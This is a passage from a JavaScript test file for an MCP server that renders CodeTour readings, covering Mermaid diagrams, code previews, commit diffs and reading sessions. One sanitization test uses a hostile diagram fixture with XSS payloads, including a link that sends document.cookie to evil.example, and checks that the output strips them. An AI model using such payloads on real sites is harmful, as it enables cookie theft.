      name: "codetour_step", arguments: { sessionId, tourId: id, stepIndex: 0 }
    });
    assert.notEqual(back.isError, true);
    assert.match(back.structuredContent?.step?.descriptionHtml ?? "", /data:image\/svg\+xml;base64,/);
  });
});

test("the served bundle carries diagram zoom and reset controls under its existing CSP", { timeout: 60000 }, async () => {
  // Ticket #467, criterion 1 (zoom, pan, reset): the single-file bundle
  // exposes per-diagram controls — zoom in, zoom out and reset — as static
  // template markup the view clones around each drawn diagram; pan is a
  // pointer drag on the diagram image itself. Observed on the served
  // resource, not through internals. The controls run inside the same
  // nonce'd module script, so the #466 CSP needs no new origin.
  await withMcpAppServer({ "plain.tour": {
    title: "Plain fixture",
    steps: [{ title: "Plain step", description: "Plain description", file: "src/a.ts", line: 1 }]
  } }, async ({ client }) => {
    const resource = await client.readResource({ uri: "ui://codetour/reader" });
    const bundle = resource.contents[0]?.text ?? "";
    assert.match(bundle, /<template id="diagram-controls">/, "the bundle carries the diagram controls template");
    assert.match(bundle, /data-diagram-action="zoom-in"/, "a zoom-in control exists");
    assert.match(bundle, /data-diagram-action="zoom-out"/, "a zoom-out control exists");
    assert.match(bundle, /data-diagram-action="reset"/, "a reset control exists");

    // The #466 policy is unchanged: no new origin is needed for the controls.
    const csp = bundle.match(/<meta[^>]+http-equiv="Content-Security-Policy"[^>]+content="([^"]+)"/i)?.[1] ?? "";
    assert.match(csp, /default-src 'none'/, "everything is still denied by default");
    assert.match(csp, /img-src data:/, "diagram images still load from data: URIs only");
    assert.doesNotMatch(csp, /img-src[^;]*https?:/i, "no external image origin was added");
    assert.doesNotMatch(csp, /script-src[^;]*'unsafe-inline'/, "scripts still require the per-read nonce");
  });
});

test("an invalid Mermaid syntax gives a readable diagnostic without blocking the description or navigation", { timeout: 60000 }, async () => {
  // Ticket #467, criterion 2: a captioned fence whose Mermaid source does not
  // parse is replaced by the shared renderer's compact warning, inline in the
  // description — the surrounding text and step navigation stay usable, and
  // no model call is involved (the reading path imports no agent client).
  await withMcpAppServer({ "broken.tour": {
    title: "Broken diagram fixture",
    steps: [
      {
        title: "Broken diagram step",
        description: [
          "# Readable heading",
          "",
          "Text before the broken diagram.",
          "",
          "**Diagram — Broken**",
          "```mermaid",
          "flowchart TD",
          "  A[broken --> B[",
          "```",
          "",
          "Text after the broken diagram."
        ].join("\n"),
        file: "src/first.ts",
        line: 1
      },
      { title: "Plain step", description: "Second description", file: "src/second.ts", line: 2 }
    ]
  } }, async ({ client }) => {
    const opened = await openAndRead(client);
    assert.notEqual(opened.isError, true, "the invalid diagram does not fail the reading");
    const step = opened.structuredContent?.step;
    assert.equal(step?.title, "Broken diagram step");
    const html = step?.descriptionHtml ?? "";
    assert.match(html, /could not be rendered/, "the shared compact warning is shown inline");
    assert.match(html, /<h1>Readable heading<\/h1>/, "the rest of the description still renders");
    assert.match(html, /Text before the broken diagram\./, "the text before survives");
    assert.match(html, /Text after the broken diagram\./, "the text after survives");
    assert.doesNotMatch(html, /data:image\/svg\+xml;base64,/, "no broken image element is emitted");

    // Navigation on the same reading still works, in both directions.
    const id = opened.structuredContent?.selectedTourId;
    const sessionId = opened.structuredContent?.sessionId;
    const second = await client.callTool({
      name: "codetour_step", arguments: { sessionId, tourId: id, stepIndex: 1 }
    });
    assert.notEqual(second.isError, true);
    assert.equal(second.structuredContent?.selectedIndex, 1);
    assert.equal(second.structuredContent?.step?.title, "Plain step");
    const back = await client.callTool({
      name: "codetour_step", arguments: { sessionId, tourId: id, stepIndex: 0 }
    });
    assert.notEqual(back.isError, true);
    assert.equal(back.structuredContent?.selectedIndex, 0);
    assert.match(back.structuredContent?.step?.descriptionHtml ?? "", /could not be rendered/);
  });
});

test("a malicious Mermaid diagram is sandboxed: sanitized SVG, no external reference, no model call", { timeout: 60000 }, async () => {
  // Ticket #467, criterion 3: a captioned fence carrying script injection in
  // labels and javascript:/https: click callbacks still renders — and what
  // reaches the reader is the shared renderer's sanitized SVG (mermaid
  // securityLevel "strict" + sanitizeSvg), inside a bundle whose CSP denies
  // every external origin. The reading path exposes only read-only
  // discovery/rendering tools and imports no agent or model client, so no
  // model call is possible in this flow; the test exercises the complete
  // read-and-navigate flow with no agent configured.
  await withMcpAppServer({ "evil.tour": {
    title: "Hostile diagram fixture",
    steps: [
      {
        title: "Hostile diagram step",
        description: [
          "Text before the hostile diagram.",
          "",
          "**Diagram — Attack**",
          "```mermaid",
          "flowchart TD",
          "  A[\"<script>alert(1)</script>\"] --> B[\"<img src=x onerror=alert(1)>\"]",
          "  click A \"javascript:alert(1)\"",
          "  click B \"https://evil.example/exfil?d=document.cookie\"",
          "```",
          "",
          "Text after the hostile diagram."
        ].join("\n"),
        file: "src/first.ts",
        line: 1
      },
      { title: "Plain step", description: "Second description", file: "src/second.ts", line: 2 }
    ]
  } }, async ({ client }) => {
    const opened = await openAndRead(client);
    assert.notEqual(opened.isError, true, "the hostile diagram does not fail the reading");
    const html = opened.structuredContent?.step?.descriptionHtml ?? "";
    assert.doesNotMatch(html, /<script|onerror=|onclick=|onload=|href="javascript:|href="http/i,
      "no executable markup or external href reaches the description HTML");
    assert.match(html, /Text before the hostile diagram\./, "the text before survives");
    assert.match(html, /Text after the hostile diagram\./, "the text after survives");

    // The diagram still renders: what must be proven is that a REAL render is
    // sanitized, not merely that a rejected fence shows a warning.
    const image = html.match(/<img[^>]+src="data:image\/svg\+xml;base64,([A-Za-z0-9+/=]+)"[^>]*>/);
    assert.ok(image, "the hostile fence still renders as an SVG image");
    const svg = Buffer.from(image[1], "base64").toString("utf8");
    assert.doesNotMatch(svg, /<script|<foreignObject|<iframe|<image|javascript:/i,
      "the drawn SVG carries no script, embedded document, image or javascript: URI");
    assert.doesNotMatch(svg, /\son[a-z]+\s*=/i, "the drawn SVG carries no event-handler attribute");
    assert.doesNotMatch(svg, /(?:xlink:)?href="(?!#)[^"]*"/i,
      "the drawn SVG carries no external href (only fragment references may remain)");
    assert.doesNotMatch(svg, /url\((?!#)[^)]*\)/i,
      "the drawn SVG carries no external CSS url() reference");
    assert.doesNotMatch(svg, /evil\.example|alert\(/, "the attack payload is nowhere in the output");

    // Navigation on the same reading still works, in both directions.
    const id = opened.structuredContent?.selectedTourId;
    const sessionId = opened.structuredContent?.sessionId;
    const second = await client.callTool({
      name: "codetour_step", arguments: { sessionId, tourId: id, stepIndex: 1 }
    });
    assert.notEqual(second.isError, true);
    assert.equal(second.structuredContent?.step?.title, "Plain step");
    const back = await client.callTool({
      name: "codetour_step", arguments: { sessionId, tourId: id, stepIndex: 0 }
    });
    assert.notEqual(back.isError, true);
    assert.equal(back.structuredContent?.selectedIndex, 0);

    // The served bundle still denies every external origin, so even a
    // sanitizer regression could not turn into a network request.
    const resource = await client.readResource({ uri: "ui://codetour/reader" });
    const bundle = resource.contents[0]?.text ?? "";
    const csp = bundle.match(/<meta[^>]+http-equiv="Content-Security-Policy"[^>]+content="([^"]+)"/i)?.[1] ?? "";
    assert.match(csp, /default-src 'none'/);
    assert.match(csp, /img-src data:/);
    assert.doesNotMatch(csp, /img-src[^;]*https?:/i);
    assert.doesNotMatch(bundle, /<script[^>]+src="https?:/i, "no external script");
    assert.doesNotMatch(bundle, /<link[^>]+href="https?:/i, "no external stylesheet");
  });
});

test("an unavailable image leaves the text and navigation usable without a model call", { timeout: 60000 }, async () => {
  // Ticket #466, criterion 3. The reading path exposes only read-only
  // discovery/rendering tools and imports no agent or model client, so no
  // model call is possible in this flow; the test exercises the complete
  // read-and-navigate flow with no agent configured. Deliberately no
  // images/missing.png in the fixture: the reference is unavailable.
  await withMcpAppServer({ "missing-image.tour": {
    title: "Missing image fixture",
    steps: [
      {
        title: "Step with missing image",
        description: [
          "# Before the image.",
          "",
          "![Ghost](images/missing.png)",
          "",
          "After the image."
        ].join("\n"),
        file: "src/first.ts",
        line: 1
      },
      { title: "Plain step", description: "Second description", file: "src/second.ts", line: 2 }
    ]
  } }, async ({ client }) => {
    const opened = await openAndRead(client);
    const html = opened.structuredContent?.step?.descriptionHtml ?? "";
    assert.match(html, /could not be loaded/, "the shared compact warning replaces the image");
    assert.match(html, /Before the image\./, "the text before the image survives");
    assert.match(html, /After the image\./, "the text after the image survives");
    assert.doesNotMatch(html, /<img/, "no broken image element is emitted");

    // Navigation on the same reading still works, in both directions.
    const id = opened.structuredContent?.selectedTourId;
    const sessionId = opened.structuredContent?.sessionId;
    const second = await client.callTool({
      name: "codetour_step", arguments: { sessionId, tourId: id, stepIndex: 1 }
    });
    assert.notEqual(second.isError, true);
    assert.equal(second.structuredContent?.selectedIndex, 1);
    assert.equal(second.structuredContent?.step?.title, "Plain step");
    const back = await client.callTool({
      name: "codetour_step", arguments: { sessionId, tourId: id, stepIndex: 0 }
    });
    assert.notEqual(back.isError, true);
    assert.equal(back.structuredContent?.selectedIndex, 0);
    assert.match(back.structuredContent?.step?.descriptionHtml ?? "", /could not be loaded/);
  });
});

test("a file step reading surfaces the target, Tour Anchor, Code Provenance and code (ticket #468)",
  { timeout: 60000 }, async () => {
    await withMcpAppServer({ "code.tour": {
      title: "Code reading",
      steps: [
        { title: "Beginning", description: "First description", file: "src/first.ts", line: 2 }
      ]
    } }, async ({ client, root }) => {
      // Commit the source file so the Tour Workspace is clean: its current
      // code reads as "Current code", not "Local changes".
      mkdirSync(path.join(root, "src"), { recursive: true });
      writeFileSync(path.join(root, "src", "first.ts"), [
        "// shared header",
        "const alpha = 1;",
        "const beta = 2;",
        "const gamma = 3;",
        "const delta = 4;"
      ].join("\n") + "\n");
      git(root, "add", "-A");
      git(root, "commit", "-qm", "base");

      const opening = await openAndRead(client);
      const step = opening.structuredContent?.step;
      // The cible and the Tour Anchor: the target with the anchor line the
      // shared resolution settled on, spelled the way every reader spells it.
      assert.equal(step?.target, "src/first.ts:2");
      assert.equal(step?.line, 2);
      // The Code Provenance of the displayed version: a clean Tour Workspace
      // reads as the current code.
      assert.equal(step?.provenance, "Current code");
      // The code the shared Step Context resolution displays: the numbered
      // preview around the Tour Anchor.
      assert.equal(step?.code?.kind, "code");
      assert.equal(step?.code?.anchorLine, 2);
      // Line 2 of the fixture file is `const alpha = 1;`, numbered 1-based.
      assert.match(step?.code?.text ?? "", /^\s*2\s+const alpha = 1;/m);
      assert.match(step?.code?.text ?? "", /const gamma = 3;/);
      // The description travels with the code, never instead of it.
      assert.equal(step?.description, "First description");

      // A local edit changes the provenance label, not the reading flow.
      writeFileSync(path.join(root, "src", "first.ts"), "const locallyEdited = 1;\n");
      const id = opening.structuredContent?.selectedTourId;
      const sessionId = opening.structuredContent?.sessionId;
      const edited = await client.callTool({
        name: "codetour_step", arguments: { sessionId, tourId: id, stepIndex: 0 }
      });
      assert.notEqual(edited.isError, true);
      assert.equal(edited.structuredContent?.step?.provenance, "Local changes");
      assert.equal(edited.structuredContent?.step?.description, "First description");
    });
  });

test("an invalid anchor and unavailable code keep the description visible (ticket #468)",
  { timeout: 60000 }, async () => {
    await withMcpAppServer({ "code.tour": {
      title: "Edge cases",
      steps: [
        { title: "Clamped anchor", description: "Anchor past the end.", file: "src/first.ts", line: 999 },
        { title: "Invalid pattern", description: "A broken pattern.", file: "src/first.ts", pattern: "([invalid" },
        { title: "Missing file", description: "The file is gone.", file: "src/gone.ts", line: 1 },
        { title: "Binary file", description: "A binary target.", file: "src/logo.bin", line: 1 }
      ]
    } }, async ({ client, root }) => {
      mkdirSync(path.join(root, "src"), { recursive: true });
      writeFileSync(path.join(root, "src", "first.ts"), [
        "// shared header",
        "const alpha = 1;",
        "const beta = 2;",
        "const gamma = 3;",
        "const delta = 4;"
      ].join("\n") + "\n");
      // A committed binary target: a NUL byte makes it undisplayable, and the
      // commit keeps the Tour Workspace clean for the other steps.
      writeFileSync(path.join(root, "src", "logo.bin"), Buffer.from([0x61, 0x00, 0x62]));
      git(root, "add", "-A");
      git(root, "commit", "-qm", "base");

      const opening = await openAndRead(client);
      const id = opening.structuredContent?.selectedTourId;
      const sessionId = opening.structuredContent?.sessionId;
      const read = async index => {
        const result = await client.callTool({
          name: "codetour_step", arguments: { sessionId, tourId: id, stepIndex: index }
        });
        assert.notEqual(result.isError, true, "step " + index + " must not error");
        return result.structuredContent?.step;
      };

      // An anchor past the end of the file is clamped with its diagnostic shown;
      // the code and the description both stay readable (ADR 0043).
      const clamped = await read(0);
      assert.equal(clamped?.target, "src/first.ts:5");
      assert.equal(clamped?.line, 5);
      assert.match(clamped?.note ?? "", /beyond the file's 5 lines; line 5 is used/);
      assert.equal(clamped?.code?.kind, "code");
      assert.equal(clamped?.code?.anchorLine, 5);
      assert.equal(clamped?.description, "Anchor past the end.");

      // An invalid anchor pattern sends the whole file with its diagnostic; the
      // description is not masked.
      const pattern = await read(1);
      assert.equal(pattern?.note, "The anchor pattern is invalid; the whole file is sent.");
      assert.equal(pattern?.code?.kind, "code");
      assert.match(pattern?.code?.text ?? "", /const delta = 4;/);
      assert.equal(pattern?.description, "A broken pattern.");

      // A missing file is reported as unavailable, never substituted by another
      // version; the description stays visible.
      const missing = await read(2);
      assert.equal(missing?.code?.kind, "unavailable");
      assert.equal(missing?.code?.diagnostic, "file not found");
      assert.equal(missing?.code?.text, undefined);
      assert.equal(missing?.provenance, "Code unavailable");
      assert.equal(missing?.description, "The file is gone.");

      // A binary target is reported, never displayed.
      const binary = await read(3);
      assert.equal(binary?.code?.kind, "unavailable");
      assert.equal(binary?.code?.diagnostic, "binary file not displayable");
      assert.equal(binary?.description, "A binary target.");
    });
  });

/**
 * Builds the Changes Tour fixture inside `withMcpAppServer`: two commits
 * (base, arrival) holding a modified, a created, a deleted and a renamed
 * file. Returns the persisted commit SHAs the Tour must declare (ADR 0018).
 */
function commitChangesFixture(root) {
  mkdirSync(path.join(root, "src"), { recursive: true });
  writeFileSync(path.join(root, "src", "example.ts"), "const alpha = 1;\nconst beta = 2;\n");
  writeFileSync(path.join(root, "src", "removed.ts"), "const removed = 1;\n");
  writeFileSync(path.join(root, "src", "old.ts"), "const before = 1;\n");
  git(root, "add", "-A");
  git(root, "commit", "-qm", "base");
  const baseRef = git(root, "rev-parse", "HEAD");
  writeFileSync(path.join(root, "src", "example.ts"),
    "const alpha = 1;\nconst beta = 22;\nconst gamma = 3;\n");
  rmSync(path.join(root, "src", "removed.ts"));
  renameSync(path.join(root, "src", "old.ts"), path.join(root, "src", "new.ts"));
  writeFileSync(path.join(root, "src", "new.ts"), "const before = 1;\nconst after = 2;\n");
  writeFileSync(path.join(root, "src", "created.ts"), "export const created = true;\n");
  git(root, "add", "-A");
  git(root, "commit", "-qm", "arrival");
  const ref = git(root, "rev-parse", "HEAD");
  return { baseRef, ref };
}

test("a Changes Tour reads its diffs and Step Diff Links from the persisted snapshots, never the modified worktree (ticket #468)",
  { timeout: 60000 }, async () => {
    await withMcpAppServer({}, async ({ client, root }) => {
      const { baseRef, ref } = commitChangesFixture(root);
      writeFileSync(path.join(root, ".tours", "changes.tour"), JSON.stringify({
        title: "Changes",
        baseRef,
        ref,
        steps: [
          { title: "Modified", description: "The modification.", file: "src/example.ts", display: "diff", line: 2 },
          { title: "Created", description: "The creation.", file: "src/created.ts", display: "diff" },
          { title: "Deleted", description: "The deletion.", file: "src/removed.ts", display: "diff" },
          { title: "Renamed", description: "The rename.", file: "src/new.ts", baseFile: "src/old.ts", display: "diff" }
        ]
      }));
      // Local, uncommitted modifications that must not leak into the reading:
      // the persisted snapshots are the only version a diff Step displays
      // (ADR 0018, ADR 0043 — no silent substitution).
      writeFileSync(path.join(root, "src", "example.ts"), "WRONG WORKTREE CONTENT\n");
      writeFileSync(path.join(root, "src", "new.ts"), "WRONG RENAME CONTENT\n");
      writeFileSync(path.join(root, "src", "removed.ts"), "WRONG RESURRECTED CONTENT\n");
      rmSync(path.join(root, "src", "created.ts"));

      const opening = await openAndRead(client);
      const id = opening.structuredContent?.selectedTourId;
      const sessionId = opening.structuredContent?.sessionId;
      const read = async index => {
        const result = await client.callTool({
          name: "codetour_step", arguments: { sessionId, tourId: id, stepIndex: index }
        });
        assert.notEqual(result.isError, true, "step " + index + " must not error");
        return result.structuredContent?.step;
      };
      const base7 = baseRef.slice(0, 7);
      const ref7 = ref.slice(0, 7);

      // The modified file: the complete unified diff of the two commits.
      const modified = await read(0);
      assert.equal(modified?.code?.kind, "diff");
      const rows = (modified?.code?.text ?? "").split("\n");
      assert.equal(rows[0], "diff --git a/src/example.ts b/src/example.ts");
      assert.ok(rows.includes("-const beta = 2;"), rows.join("\n"));
      assert.ok(rows.includes("+const beta = 22;"), rows.join("\n"));
      assert.ok(rows.includes("+const gamma = 3;"), rows.join("\n"));
      assert.doesNotMatch(modified?.code?.text ?? "", /WRONG WORKTREE CONTENT/);
      assert.deepEqual(modified?.code?.comparison, {
        baseFile: "src/example.ts", baseRef, file: "src/example.ts", ref
      });
      assert.equal(modified?.provenance, "Comparison " + base7 + " → " + ref7);
      assert.equal(modified?.target, "src/example.ts:2");
      assert.equal(modified?.description, "The modification.");
      // The Step Diff Link names the file and both commits, and its sides are
      // the materialised snapshots — the commits' bytes, not the worktree's.
      const link = modified?.diffLink;
      assert.equal(link?.kind, "ready");
      assert.equal(
        link?.label,
        "Step Diff Link — src/example.ts: base `" + base7 + "` → arrival `" + ref7 + "`"
      );
      assert.equal(link?.baseAbsent, false);
      assert.equal(link?.arrivalAbsent, false);
      assert.equal(link?.targetUrl, link?.arrivalUrl);
      assert.equal(
        link?.command,
        "Native diff: `codetour --internal-open-step-diff .tours/changes.tour 1`"
      );
      const pair = base7 + ".." + ref7;
      const arrivalPath = fileURLToPath(link?.arrivalUrl ?? "");
      assert.ok(
        arrivalPath.endsWith(path.join(pair, "arrival", "src", "example.ts")),
        arrivalPath
      );
      assert.equal(readFileSync(arrivalPath, "utf8"),
        "const alpha = 1;\nconst beta = 22;\nconst gamma = 3;\n");
      const basePath = fileURLToPath(link?.baseUrl ?? "");
      assert.ok(basePath.endsWith(path.join(pair, "base", "src", "example.ts")), basePath);
      assert.equal(readFileSync(basePath, "utf8"), "const alpha = 1;\nconst beta = 2;\n");

      // The created file: every line an addition, the empty base side named.
      const created = await read(1);
      assert.equal(created?.code?.kind, "diff");
      assert.match(created?.code?.text ?? "", /--- \/dev\/null/);
      assert.match(created?.code?.text ?? "", /\+export const created = true;/);
      assert.doesNotMatch(created?.code?.text ?? "", /WRONG/);
      assert.equal(created?.diffLink?.baseAbsent, true);
      assert.equal(created?.diffLink?.arrivalAbsent, false);
      assert.match(created?.diffLink?.label ?? "", / — created in the arrival commit$/);
      assert.equal(created?.description, "The creation.");

      // The deleted file: every line a deletion, the empty arrival side named,
      // and the link opening the side that exists.
      const deleted = await read(2);
      assert.equal(deleted?.code?.kind, "diff");
      assert.match(deleted?.code?.text ?? "", /\+\+\+ \/dev\/null/);
      assert.match(deleted?.code?.text ?? "", /-const removed = 1;/);
      assert.doesNotMatch(deleted?.code?.text ?? "", /WRONG RESURRECTED CONTENT/);
      assert.equal(deleted?.diffLink?.arrivalAbsent, true);
      assert.equal(deleted?.diffLink?.targetUrl, deleted?.diffLink?.baseUrl);
      assert.match(deleted?.diffLink?.label ?? "", / — absent from the arrival commit$/);
      assert.equal(
        readFileSync(fileURLToPath(deleted?.diffLink?.baseUrl ?? ""), "utf8"),
        "const removed = 1;\n"
      );
      assert.equal(deleted?.description, "The deletion.");

      // The renamed file: one diff of both declared paths, each side read at
      // its own path in its own commit.
      const renamed = await read(3);
      assert.equal(renamed?.code?.kind, "diff");
      const renamedRows = (renamed?.code?.text ?? "").split("\n");
      assert.equal(renamedRows[0], "diff --git a/src/old.ts b/src/new.ts");
      assert.ok(renamedRows.includes("rename from src/old.ts"), renamedRows.join("\n"));
      assert.ok(renamedRows.includes("rename to src/new.ts"), renamedRows.join("\n"));
      assert.ok(renamedRows.includes("+const after = 2;"), renamedRows.join("\n"));
      assert.doesNotMatch(renamed?.code?.text ?? "", /WRONG RENAME CONTENT/);
      assert.deepEqual(renamed?.code?.comparison, {
        baseFile: "src/old.ts", baseRef, file: "src/new.ts", ref
      });
      assert.equal(
        readFileSync(fileURLToPath(renamed?.diffLink?.baseUrl ?? ""), "utf8"),
        "const before = 1;\n"
      );
      assert.equal(
        readFileSync(fileURLToPath(renamed?.diffLink?.arrivalUrl ?? ""), "utf8"),
        "const before = 1;\nconst after = 2;\n"
      );
      assert.equal(renamed?.description, "The rename.");
    });
  });

test("an inaccessible commit is reported as unavailable, never substituted, and the description stays (ticket #468)",
  { timeout: 60000 }, async () => {
    await withMcpAppServer({}, async ({ client, root }) => {
      const { baseRef } = commitChangesFixture(root);
      // The Tour names an arrival commit Git cannot read; the worktree holds a
      // file of the same name that must never be shown in its place (ADR 0043).
      const missing = "f".repeat(40);
      writeFileSync(path.join(root, ".tours", "broken.tour"), JSON.stringify({
        title: "Broken changes",
        baseRef,
        ref: missing,
        steps: [
          { title: "Modified", description: "The modification.", file: "src/example.ts", display: "diff" }
        ]
      }));

      const opening = await openAndRead(client);
      const sessionId = opening.structuredContent?.sessionId;
      // The broken Tour is discovered and listed; selecting it reads the
      // unavailable comparison rather than failing the whole reading.
      const tours = opening.structuredContent?.tours ?? [];
      const broken = tours.find(tour => tour.title === "Broken changes");
      assert.ok(broken, "the broken Tour is discovered: " + JSON.stringify(tours.map(t => t.title)));
      const result = await client.callTool({
        name: "codetour_step", arguments: { sessionId, tourId: broken.id, stepIndex: 0 }
      });
      assert.notEqual(result.isError, true);
      const step = result.structuredContent?.step;
      const reason =
        "The comparison of src/example.ts between " + baseRef + " and " + missing +
        " is unavailable: Invalid persisted Git commit " + missing + ".";
      assert.equal(step?.code?.kind, "unavailable");
      assert.equal(step?.code?.diagnostic, reason);
      assert.equal(step?.code?.text, undefined, "no other version of the code is substituted");
      assert.doesNotMatch(JSON.stringify(step?.code ?? {}), /const alpha = 1;/);
      assert.equal(step?.provenance, "Code unavailable (" + missing.slice(0, 7) + " inaccessible)");
      assert.equal(step?.diffLink?.kind, "unavailable");
      assert.equal(step?.diffLink?.label, "Step Diff Link — " + reason);
      assert.equal(step?.diffLink?.targetUrl, undefined, "an unavailable comparison opens no link");
      assert.equal(step?.description, "The modification.");
    });
  });

test("the step target carries a Host file URL the host adapter can open, and states the limit when it cannot (ticket #468)",
  { timeout: 60000 }, async () => {
    await withMcpAppServer({ "code.tour": {
      title: "Targets",
      steps: [
        { title: "File", description: "A file target.", file: "src/first.ts", line: 3 },
        { title: "Missing", description: "A missing target.", file: "src/gone.ts", line: 1 },
        { title: "View", description: "A view target.", view: "explorer" },
        { title: "External", description: "A web URI.", uri: "https://example.com/doc" }
      ]
    } }, async ({ client, root }) => {
      mkdirSync(path.join(root, "src"), { recursive: true });
      writeFileSync(path.join(root, "src", "first.ts"), [
        "// shared header",
        "const alpha = 1;",
        "const beta = 2;",
        "const gamma = 3;",
        "const delta = 4;"
      ].join("\n") + "\n");
      git(root, "add", "-A");
      git(root, "commit", "-qm", "base");

      // The reading tools stay away from the model: the selection tool is
      // app-only and read-only, so everything below is reading without LLM.
      const tools = (await client.listTools()).tools;
      const selection = tools.find(t => t.name === "codetour_step");
      assert.deepEqual(selection?._meta?.ui?.visibility, ["app"]);
      assert.equal(selection?.annotations?.readOnlyHint, true);
      assert.equal(tools.find(t => t.name === "show_codetour")?._meta?.ui?.resourceUri, "ui://codetour/reader");

      const opening = await openAndRead(client);
      const id = opening.structuredContent?.selectedTourId;
      const sessionId = opening.structuredContent?.sessionId;
      const read = async index => {
        const result = await client.callTool({
          name: "codetour_step", arguments: { sessionId, tourId: id, stepIndex: index }
        });
        assert.notEqual(result.isError, true, "step " + index + " must not error");
        return result.structuredContent?.step;
      };

      // An existing workspace file: the Host file URL of the target, its
      // anchor line travelling as the #L fragment the Host parses.
      const file = await read(0);
      assert.equal(typeof file?.targetUrl, "string");
      const url = file.targetUrl;
      assert.ok(url.startsWith("file://"), url);
      assert.ok(url.endsWith("#L3"), url);
      assert.equal(
        realpathSync.native(fileURLToPath(url.slice(0, url.indexOf("#")))),
        realpathSync.native(path.join(root, "src", "first.ts"))
      );

      // A missing file, a view and a non-file URI name no openable target:
      // the limit is stated, never a substituted target.
      const missing = await read(1);
      assert.equal(missing?.targetUrl, undefined);
      assert.equal(missing?.code?.diagnostic, "file not found");
      const view = await read(2);
      assert.equal(view?.targetUrl, undefined);
      assert.equal(view?.note, "action available only in VS Code");
      assert.equal(view?.description, "A view target.");
      const external = await read(3);
      assert.equal(external?.targetUrl, undefined);
      assert.equal(external?.note, "action available only in VS Code");

      // The bundled UI carries the surfaces these facts render into.
      const resource = await client.readResource({ uri: "ui://codetour/reader" });
      const html = resource.contents[0]?.text ?? "";
      for (const id of ["provenance", "note", "code", "diffLinkLabel", "openTarget"]) {
        assert.ok(html.includes(`id="${id}"`), "the bundle carries #" + id);
      }
    });
  });

// ---------------------------------------------------------------------------
// Ticket #464 — the shared reading-session manager at the MCP seam.
// ---------------------------------------------------------------------------

/** A second Tour fixture, titled so discovery sorts it after "Protocol fixture". */
const otherTour = {
  title: "ZZZ Other fixture",
  steps: [{ title: "Other step", description: "Other description", file: "src/other.ts", line: 3 }]
};

/** A three-step Tour for concurrency tests, where every select is a change. */
const threeStepTour = {
  title: "Protocol fixture",
  steps: [
    { title: "Beginning", description: "First description", file: "src/first.ts", line: 1 },
    { title: "Middle", description: "Middle description", file: "src/middle.ts", line: 2 },
    { title: "Next", description: "Second description", file: "src/second.ts", line: 3 }
  ]
};

test("the reader issues an explicit session identity and a selection revision with every reading (ticket #464)", { timeout: 60000 }, async () => {
  await withMcpAppServer({ "sample.tour": twoStepTour }, async ({ client, root }) => {
    const opened = await openAndRead(client);
    const sessionId = opened.structuredContent?.sessionId;
    assert.equal(typeof sessionId, "string", "the opening carries the reading-session identity");
    assert.ok(sessionId.length > 0);
    assert.equal(opened.structuredContent?.revision, 0, "a fresh selection is revision 0");
    assert.equal(
      opened.structuredContent?.workspace,
      root,
      "the reading names the canonical Tour Workspace (ADR 0037)"
    );

    // Navigation carries the same identity and bumps the revision.
    const tourId = opened.structuredContent?.selectedTourId;
    const stepped = await client.callTool({
      name: "codetour_step", arguments: { sessionId, tourId, stepIndex: 1 }
    });
    assert.notEqual(stepped.isError, true);
    assert.equal(stepped.structuredContent?.sessionId, sessionId);
    assert.equal(stepped.structuredContent?.revision, 1, "an actual change of Step bumps the revision");
    assert.equal(stepped.structuredContent?.selectedIndex, 1);

    // Re-selecting the Step already selected bumps nothing (ADR 0049).
    const same = await client.callTool({
      name: "codetour_step", arguments: { sessionId, tourId, stepIndex: 1 }
    });
    assert.notEqual(same.isError, true);
    assert.equal(same.structuredContent?.revision, 1);
  });
});

test("a selection without an explicit session association is refused, never inferred (ticket #464)", { timeout: 60000 }, async () => {
  await withMcpAppServer({ "sample.tour": twoStepTour }, async ({ client }) => {
    const opened = await openAndRead(client);
    const sessionId = opened.structuredContent?.sessionId;
    const tourId = opened.structuredContent?.selectedTourId;

    // No session identity at all: with a reading session already open the
    // association is ambiguous, so the server asks for it explicitly instead
    // of guessing which reader this call belongs to.
    const ambiguous = await client.callTool({
      name: "codetour_step", arguments: { tourId, stepIndex: 1 }
    });
    assert.equal(ambiguous.isError, true);
    assert.match(ambiguous.content?.[0]?.text ?? "", /session/i);

    // A thread-flavoured identity the server never issued is refused too:
    // identity is never deduced from the thread an Entrypoint opened in.
    const unknown = await client.callTool({
      name: "codetour_step", arguments: { sessionId: "thread-42", tourId, stepIndex: 1 }
    });
    assert.equal(unknown.isError, true);
    assert.match(unknown.content?.[0]?.text ?? "", /session/i);

    // Restoring with an identity the server never issued is refused as well.
    const unknownOpen = await client.callTool({
      name: "show_codetour", arguments: { sessionId: "thread-42" }
    });
    assert.equal(unknownOpen.isError, true);

    // No refusal mutated the reading: the session still holds its selection.
    const after = await openAndRead(client, sessionId);
    assert.equal(after.structuredContent?.selectedIndex, 0);
    assert.equal(after.structuredContent?.revision, 0);
  });
});

test("two concurrent views on one workspace keep their selections apart (ticket #464)", { timeout: 60000 }, async () => {
  await withMcpAppServer({ "sample.tour": twoStepTour, "other.tour": otherTour }, async ({ client }) => {
    const viewA = await openAndRead(client);
    const viewB = await openAndRead(client);
    const sessionA = viewA.structuredContent?.sessionId;
    const sessionB = viewB.structuredContent?.sessionId;
    assert.notEqual(sessionA, sessionB, "each view opens its own reading session");

    // View A walks to the second Step and to the other Tour.
    const tourA = viewA.structuredContent?.selectedTourId;
    await client.callTool({
      name: "codetour_step", arguments: { sessionId: sessionA, tourId: tourA, stepIndex: 1 }
    });

    // View B still reads its own first Step, at its own revision.
    const b = await openAndRead(client, sessionB);
    assert.equal(b.structuredContent?.selectedIndex, 0, "view B's selection is untouched");
    assert.equal(b.structuredContent?.revision, 0);

    // View A gets its own selection back when it presents its identity again.
    const a = await openAndRead(client, sessionA);
    assert.equal(a.structuredContent?.selectedIndex, 1);
    assert.equal(a.structuredContent?.revision, 1);
  });
});

test("reopening without the session identity starts a new, isolated session (ticket #464)", { timeout: 60000 }, async () => {
  await withMcpAppServer({ "sample.tour": twoStepTour }, async ({ client }) => {
    const opened = await openAndRead(client);
    const sessionId = opened.structuredContent?.sessionId;
    const tourId = opened.structuredContent?.selectedTourId;
    await client.callTool({
      name: "codetour_step", arguments: { sessionId, tourId, stepIndex: 1 }
    });

    // A new opening presents no identity: it is a new session and reuses no
    // undue state, even though another session holds a non-default selection.
    const fresh = await openAndRead(client);
    assert.notEqual(fresh.structuredContent?.sessionId, sessionId);
    assert.equal(fresh.structuredContent?.selectedIndex, 0, "a new session starts at the first Step");
    assert.equal(fresh.structuredContent?.revision, 0);

    // The original session still holds its own selection.
    const restored = await openAndRead(client, sessionId);
    assert.equal(restored.structuredContent?.selectedIndex, 1);
